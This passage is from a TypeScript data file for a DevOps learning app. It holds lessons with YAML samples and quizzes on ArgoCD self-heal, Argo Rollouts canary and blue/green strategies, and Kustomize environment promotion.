          title: 'ArgoCD Automated Sync + HPA ignoreDifferences',
          description: 'Auto-heal manual drift without fighting HorizontalPodAutoscaler.',
          language: 'yaml',
          code: `spec:
  syncPolicy:
    automated:
      prune: true
      selfHeal: true
    syncOptions:
      - CreateNamespace=true
  ignoreDifferences:
    - group: apps
      kind: Deployment
      jsonPointers:
        - /spec/replicas`
        },
        quiz: [
          {
            id: 'q-drift-1',
            question: 'What does `selfHeal: true` in an ArgoCD `Application` do when someone runs `kubectl edit` directly on the cluster?',
            options: [
              'Commits the kubectl edit back into Git',
              'Detects the drift and automatically reverts the live Kubernetes resource back to match Git',
              'Restarts the cluster nodes',
              'Deletes the namespace'
            ],
            correctIndex: 1,
            explanation: 'selfHeal enforces Git as the single source of truth by overwriting unauthorized live mutations.'
          },
          {
            id: 'q-drift-2',
            question: 'Why should you add `ignoreDifferences` for `/spec/replicas` when using a `HorizontalPodAutoscaler` (HPA)?',
            options: [
              'HPA deletes Deployments',
              'Otherwise ArgoCD sees HPA scaling as drift and resets replicas back to the static Git value',
              'ArgoCD does not support Deployments',
              'It disables prune'
            ],
            correctIndex: 1,
            explanation: 'HPA dynamically mutates `spec.replicas`; `ignoreDifferences` prevents ArgoCD from fighting the autoscaler.'
          }
        ],
        badgeReward: 'Drift Terminator',
        playgroundType: 'gitops'
      },
      {
        id: 'canary-bluegreen-rollouts',
        title: 'Progressive Delivery: Canary & Blue/Green with Argo Rollouts',
        subtitle: 'Testing 10% traffic against Prometheus SLOs before going 100%',
        chapterId: 'ch-gitops',
        level: 'Advanced',
        estimatedMinutes: 15,
        summary:
          'Standard Kubernetes `RollingUpdate` only checks pod readiness, blindly rolling out regressions to 100% of users. **Argo Rollouts** replaces `Deployment` with `Rollout` to shift 5% -> 25% -> 100% traffic while querying Prometheus/Datadog for auto-rollback.',
        realWorldScenarioTitle: 'ReadinessProbe 200 OK While /checkout Throws 500s',
        realWorldScenarioDescription:
          'A bug breaks `/checkout` while `/healthz` still returns `200 OK`. Standard Kubernetes rolls it out to all 20 pods. Argo Rollouts catches the 5xx spike at 10% canary weight and aborts back to v1 automatically.',
        mentalModelAnalogy:
          'A standard `RollingUpdate` serves a brand-new recipe to the entire wedding banquet at once. A Canary `Rollout` serves 1 table first, checks if anyone gets food poisoning (`AnalysisTemplate`), and only then serves the hall.',
        underTheHoodNotes: [
          'Canary steps: `setWeight: 10` -> `pause: { duration: 3m }` -> `analysis` (`AnalysisTemplate`) -> `setWeight: 50` -> `100`.',
          'Blue/Green strategy spins up the full new Green ReplicaSet behind a `previewService`, runs smoke tests, then flips the `activeService` selector atomically.',
          'Integrates natively with Nginx Ingress, Gateway API, Istio, ALB, and Traefik for fine-grained traffic splitting.'
        ],
        keyTakeaways: [
          'Use Argo Rollouts `Canary` with `AnalysisTemplate` for automated metric-driven rollbacks.',
          'Use `BlueGreen` with `previewService` when you want instant atomic traffic cutover + fast rollback.',
          'Pod `/healthz` is never enough — gate rollouts on real 5xx and p99 latency metrics.'
        ],
        codeSample: {
          title: 'Argo Rollout Canary with Metric Analysis',
          description: 'Shift 10% traffic, validate error rate via Prometheus, then promote.',
          language: 'yaml',
          code: `apiVersion: argoproj.io/v1alpha1
kind: Rollout
metadata:
  name: checkout-api
spec:
  strategy:
    canary:
      steps:
        - setWeight: 10
        - pause: { duration: 3m }
        - analysis:
            templates:
              - templateName: http-5xx-slo
        - setWeight: 50
        - pause: { duration: 5m }`
        },
        quiz: [
          {
            id: 'q-roll-1',
            question: 'What happens in an Argo Rollout when the `AnalysisTemplate` metric check fails during a 10% Canary step?',
            options: [
              'It promotes to 100% anyway',
              'It automatically aborts the rollout and shifts 100% of traffic back to the stable version',
              'It deletes the Prometheus server',
              'It restarts the node'
            ],
            correctIndex: 1,
            explanation: 'Failed AnalysisRuns trigger an automatic abort and rollback to the stable ReplicaSet.'
          },
          {
            id: 'q-roll-2',
            question: 'In an Argo Rollouts Blue/Green strategy, what is the `previewService` used for?',
            options: [
              'Serving 100% of public users',
              'Routing internal smoke tests to the new Green pods before flipping `activeService`',
              'Storing logs',
              'Replacing DNS'
            ],
            correctIndex: 1,
            explanation: 'previewService lets QA/smoke tests hit the new Green ReplicaSet before live user traffic cuts over.'
          }
        ],
        badgeReward: 'Canary Strategist',
        playgroundType: 'gitops'
      },
      {
        id: 'multi-env-promotion-kustomize',
        title: 'Multi-Environment Promotion: Kustomize Overlays & ApplicationSets',
        subtitle: 'Promoting the exact tested SHA from dev → staging → prod cleanly',
        chapterId: 'ch-gitops',
        level: 'Master',
        estimatedMinutes: 15,
        summary:
          'Never rebuild Docker images per environment! Build once, test in `dev`/`staging`, and promote the exact immutable `sha-xxxxxxx` tag to `prod` by updating Kustomize `overlays/prod/kustomization.yaml` via an audited Git PR.',
        realWorldScenarioTitle: 'Rebuilt for Prod and Broke Production',
        realWorldScenarioDescription:
          'A pipeline runs `docker build` separately for staging and prod. Between builds, an unpinned npm dependency publishes a broken patch, so prod gets different bits than staging!',
        mentalModelAnalogy:
          'Kustomize `base/` is the car chassis; `overlays/staging` and `overlays/prod` are just paint + tire trim. Promotion moves the exact same tested engine (`sha-9f8a2b1`) down the line.',
        underTheHoodNotes: [
          'Kustomize `images:` transformer cleanly rewrites image tags without editing Deployment YAML templates.',
          'ArgoCD **ApplicationSets** (`list`, `git`, or `matrix` generators) template out `Application` CRDs across dozens of clusters/envs from one YAML file.',
          'Combine with a GitHub Actions PR-promoter (`gh pr create`) so promoting staging -> prod is a 1-click reviewed PR.'
        ],
        keyTakeaways: [
          'Build the container artifact ONCE; promote the exact SHA digest across environments.',
          'Use Kustomize `base/` + `overlays/{dev,staging,prod}` to eliminate copy-paste YAML drift.',
          'Use ArgoCD `ApplicationSet` to manage multi-cluster fleets declaratively.'
        ],
        codeSample: {
          title: 'overlays/prod/kustomization.yaml',
          description: 'Patch base manifests for production replicas and immutable image tag.',
          language: 'yaml',
          code: `apiVersion: kustomize.config.k8s.io/v1beta1
kind: Kustomization
namespace: prod-orders
resources:
  - ../../base
images:
  - name: ghcr.io/org/orders-api
    newTag: sha-9f8a2b1
replicas:
  - name: orders-api
    count: 6`
        },
        quiz: [
          {
            id: 'q-kuz-1',
            question: 'Why should you promote the *exact* container image tag/digest tested in staging to production instead of running `docker build` again for prod?',
            options: [
              'Docker refuses to build twice',
              'Rebuilding can pull different upstream dependencies or timestamps, violating "build once, deploy everywhere"',
              'Kustomize only works with one build',
              'Prod clusters cannot pull newly built images'
            ],
            correctIndex: 1,
            explanation: 'Promoting the exact immutable digest guarantees that what passed QA/staging is bit-for-bit what runs in production.'
          },
          {
            id: 'q-kuz-2',
            question: 'How does Kustomize avoid duplicating full 200-line Deployment YAML files across `dev`, `staging`, and `prod`?',
            options: [
              'It uses bash sed scripts',
              'Shared manifests live in `base/`, and `overlays/<env>/kustomization.yaml` applies minimal patches and `images:` tag overrides',
              'It stores YAML in PostgreSQL',
              'It runs Helm v2 Tiller'
            ],
            correctIndex: 1,
            explanation: 'Kustomize overlays layer environment-specific deltas cleanly on top of a single shared `base/`.'
          }
        ],
        badgeReward: 'GitOps Grandmaster',
        playgroundType: 'gitops'
      }
    ]
  }
];

export function getAllTopics(): Topic[] {
  return chapters.flatMap((chapter) => chapter.topics);
}

export function getTopicById(topicId: string): Topic | undefined {
  return getAllTopics().find((topic) => topic.id === topicId);
}
